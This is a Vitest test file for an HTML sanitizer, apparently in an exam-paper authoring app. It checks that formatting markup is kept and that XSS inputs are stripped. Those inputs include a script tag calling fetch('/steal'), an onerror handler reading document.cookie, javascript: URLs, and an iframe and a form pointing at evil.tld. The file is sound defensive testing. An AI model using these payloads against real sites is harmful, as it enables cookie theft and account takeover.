import { describe, expect, it } from 'vitest';
import { sanitizeHtml } from '@/lib/sanitize-html';

describe('sanitizeHtml', () => {
  describe('keeps what paper authors actually use', () => {
    it.each([
      ['cloudinary image', '<img src="https://res.cloudinary.com/demo/image/upload/v1/chart.png" alt="Task 1 chart">'],
      ['quill alignment class', '<p class="ql-align-center">Centred</p>'],
      ['inline style', '<p style="margin-bottom: 16px; line-height: 2;">Spaced</p>'],
      ['emphasis', '<p><strong>A</strong> <em>B</em> <u>C</u> <s>D</s></p>'],
      ['sub and sup', '<p>H<sub>2</sub>O and E=mc<sup>2</sup></p>'],
      ['table', '<table><thead><tr><th>Name</th></tr></thead><tbody><tr><td>(1) ...</td></tr></tbody></table>'],
      ['lists', '<ul><li>one</li></ul><ol><li>a</li></ol>'],
      ['headings', '<h2>Section A</h2><h3>Sub</h3>'],
      ['drag-drop data attributes', '<div data-value="A" data-dnd-group="g1">card</div>'],
      ['hidden input', '<input type="hidden" name="ielts_reading_answer_1" value="">'],
      ['blank placeholder', '<p>The {{q1}} rose by <strong>12%</strong>.</p>'],
    ])('%s survives unchanged', (_name, html) => {
      expect(sanitizeHtml(html).replace(/\s+/g, '')).toBe(html.replace(/\s+/g, ''));
    });
  });

  describe('removes what could act as the student', () => {
    it.each([
      ['script tag', '<p>hi</p><script>fetch("/steal")</script>'],
      ['img onerror', '<img src=x onerror="alert(document.cookie)">'],
      ['svg onload', '<svg onload="alert(1)"></svg>'],
      ['javascript: href', '<a href="javascript:alert(1)">click</a>'],
      ['iframe', '<iframe src="https://evil.tld"></iframe>'],
      ['inline handler', '<p onmouseover="alert(1)">hover</p>'],
      ['form exfiltration', '<form action="https://evil.tld"><input name="csrf"></form>'],
      ['css script vector', '<p style="background:url(javascript:alert(1))">x</p>'],
    ])('%s is neutralised', (_name, html) => {
      const out = sanitizeHtml(html);
      expect(out).not.toMatch(/<script|onerror|onload|onmouseover|javascript:|<iframe|<form/i);
    });
  });

  it('treats empty input as empty output', () => {
    for (const empty of [null, undefined, '']) {
      expect(sanitizeHtml(empty)).toBe('');
    }
  });
});
